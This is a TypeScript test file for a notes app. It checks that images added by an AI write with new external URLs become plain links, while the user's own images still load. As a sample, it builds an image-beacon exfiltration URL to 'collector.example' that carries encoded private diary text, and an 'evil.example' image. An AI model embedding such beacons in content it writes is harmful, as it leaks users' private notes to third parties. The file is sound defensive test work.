/**
 * Security review S1 (pages): an image loads by itself when a page opens, so an AI write that adds an image with a
 * new external URL could send note text to a third party. Such images become links; the user's own images do not.
 */
import test from 'node:test';
import assert from 'node:assert/strict';
import { WorkspaceStore } from './db/store';

const image = (url: string, caption = '') => ({ type: 'image' as const, content: '', parentBlockId: null, props: { url, ...(caption ? { caption } : {}) } });

test('AI writes turn new external images into links; attachments, thumbnails and user content still load', () => {
  const store = new WorkspaceStore();
  const exfil = 'https://collector.example/p.gif?d=' + encodeURIComponent('私人日记的内容');
  const page = store.createPage({ title: 'AI 写的页面', actor: 'ai', blocks: [image(exfil, '示意图'), image('/api/attachments/att-1'), image('https://i.ytimg.com/vi/x/hq.jpg')] });
  assert.deepEqual(page.blocks.map((b) => b.type), ['paragraph', 'image', 'image']);
  assert.equal(page.blocks[0].content, `[示意图](${exfil})`, 'the URL stays available as a link the user can choose to open');

  const later = store.applyPageOps(page.id, { actor: 'ai', operations: [{ type: 'insert', block: image('//evil.example/x.png') }] }).page;
  assert.equal(later.blocks.at(-1)!.type, 'paragraph', 'protocol-relative URLs are external too');

  // The user's own image keeps loading, and the AI may move, copy or restore it.
  const own = 'https://images.example/photo.jpg';
  const mine = store.createPage({ title: '我的页面', blocks: [image(own)] });
  const copy = store.duplicatePage(mine.id, '副本', 'ai');
  assert.equal(copy.blocks[0].type, 'image');
  const edited = store.applyPageOps(mine.id, { actor: 'ai', operations: [{ type: 'insert', block: { type: 'paragraph', content: 'AI 补充', parentBlockId: null, props: {} } }] }).page;
  assert.equal(edited.blocks[0].type, 'image', 'editing around an existing image leaves it alone');
  const removed = store.applyPageOps(mine.id, { actor: 'user', operations: [{ type: 'delete', blockId: edited.blocks[0].id }] });
  const restored = store.restorePageRevision(mine.id, removed.previousRevision, undefined, 'ai');
  assert.equal(restored.blocks[0].type, 'image', 'restoring history brings the user image back as an image');

  // Users can always add external images themselves.
  const userAdded = store.applyPageOps(mine.id, { actor: 'user', operations: [{ type: 'insert', block: image('https://new.example/a.png') }] }).page;
  assert.equal(userAdded.blocks.at(-1)!.type, 'image');
});
